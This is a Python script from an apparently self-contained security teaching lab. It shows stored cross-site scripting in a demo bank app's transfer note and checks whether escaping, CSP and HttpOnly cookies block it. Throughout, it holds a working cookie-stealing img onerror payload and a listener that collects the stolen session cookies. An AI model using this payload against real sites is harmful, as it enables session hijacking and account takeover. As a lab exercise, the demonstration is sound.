"""attack_xss.py - stored cross-site scripting through the transfer note.

Demonstrates (vulnerable, :5000): the note is printed with |safe, so HTML in it becomes
  live page code. bob sends alice $1 with a note holding an <img onerror=...> payload.
  When alice opens her History page in a real browser, the payload runs in her session
  and sends document.cookie to a listener this script starts on 127.0.0.1 only. The
  session cookie has no HttpOnly flag in vulnerable mode, so JavaScript can read it.
Defense (secure, :5001): Jinja auto-escaping prints the note as plain text, so no element
  is created. A Content-Security-Policy (img-src 'self', default-src 'none') is a second
  layer that would stop the beacon even if the HTML slipped through. The cookie is
  HttpOnly, a third layer that hides it from scripts.

Scope: the browser may reach only :5000/:5001 and the one listener port on 127.0.0.1
(enforced by scope.guard_browser_context). The payload only sends a cookie to that listener.
"""

from http.server import BaseHTTPRequestHandler
from http.server import ThreadingHTTPServer
import threading
from urllib.parse import parse_qs
from urllib.parse import urlsplit

from browser import browser_login
from browser import guarded_browser
from cli import Result
from cli import TargetError
from cli import demo_login
from cli import form_post
from cli import main_guard
from cli import preflight
from scope import HOST
from scope import ScopedSession
from scope import base_url
from scope import bind_loopback_only

NAME = "Stored XSS"
WAIT_FOR_PAYLOAD_SECONDS = 4


class CookieCatcher:
    """Tiny listener that records ?c=... from GET /steal. Bound to 127.0.0.1 only."""

    def __init__(self):
        self.stolen = []
        self.fired = threading.Event()
        catcher = self

        class Handler(BaseHTTPRequestHandler):
            def do_GET(self):
                parts = urlsplit(self.path)
                if parts.path == "/steal":
                    catcher.stolen.append(
                        parse_qs(parts.query).get("c", [""])[0]
                    )
                    catcher.fired.set()
                self.send_response(204)
                self.end_headers()

            def log_message(self, *args):  # keep the console clean
                pass

        self.server = ThreadingHTTPServer(
            (bind_loopback_only(HOST), 0), Handler
        )  # port 0 = free port
        self.port = self.server.server_address[1]

    def start(self):
        threading.Thread(target=self.server.serve_forever, daemon=True).start()
        return self

    def stop(self):
        self.server.shutdown()
        self.server.server_close()


def payload(port):
    # new Image().src = ... makes the browser send a GET to our listener, carrying the cookie
    return (
        "<img src=x onerror=\"new Image().src='http://%s:%d/steal?c='+"
        'encodeURIComponent(document.cookie)">' % (HOST, port)
    )


def run(mode):
    preflight(ScopedSession(), mode)
    catcher = CookieCatcher().start()
    try:
        attacker = ScopedSession()
        if not demo_login(attacker, mode, "bob"):
            raise TargetError(
                "cannot log in as demo user bob; restart the containers to reset the data"
            )
        sent = form_post(
            attacker,
            mode,
            "/transfer",
            recipient="BW-1001",
            amount="1",
            note=payload(catcher.port),
        )
        if sent.status_code != 302:
            raise TargetError(
                f"the bank refused the transfer (HTTP {sent.status_code}); restart the containers"
            )

        csp_messages = []
        with guarded_browser(extra_ports=[catcher.port]) as context:
            page = context.new_page()
            page.on(
                "console",
                lambda m: (
                    csp_messages.append(m.text)
                    if "Content Security Policy" in m.text
                    else None
                ),
            )
            if not browser_login(page, mode, "alice"):
                raise TargetError(
                    "the browser could not log in as demo user alice"
                )
            response = page.goto(base_url(mode) + "/transactions")
            catcher.fired.wait(WAIT_FOR_PAYLOAD_SECONDS)
            injected = page.locator("main img").count()
            escaped = "&lt;img" in page.content()
            csp = (
                (response.headers.get("content-security-policy") or "")
                if response
                else ""
            )
    finally:
        catcher.stop()

    if catcher.fired.is_set():
        cookie = catcher.stolen[0]
        evidence = [
            f"History page contained {injected} injected <img> element(s): the note ran as HTML",
            "payload fired and called the listener on 127.0.0.1 from alice's browser",
        ]
        if cookie:
            names = ", ".join(
                pair.split("=")[0].strip() for pair in cookie.split(";")
            )
            evidence.append(
                f"stolen cookie(s): {names}; value starts {cookie.split('=', 1)[1][:10]}..."
            )
        else:
            evidence.append(
                "the listener got an empty cookie (the cookie is HttpOnly)"
            )
        return Result(NAME, mode, True, evidence)

    evidence = [
        f"History page contained {injected} injected <img> element(s)",
        f"listener received nothing within {WAIT_FOR_PAYLOAD_SECONDS} seconds",
    ]
    if escaped and not injected:
        evidence.append(
            "the note is shown as text: the browser's DOM holds '&lt;img ...'"
        )
        defense = "blocked by auto-escaping (note printed as plain text)"
        if csp:
            defense += "; the CSP header would also stop an injected beacon"
    elif csp_messages:
        evidence.append(f"browser console: {csp_messages[0][:70]}...")
        defense = "blocked by Content-Security-Policy (the beacon request was refused)"
    else:
        defense = "blocked, but the reason is not recognised"
    return Result(NAME, mode, False, evidence, defense)


if __name__ == "__main__":
    main_guard(
        "attack_xss.py",
        "Stored XSS demo (cookie theft through a transfer note)",
        run,
    )
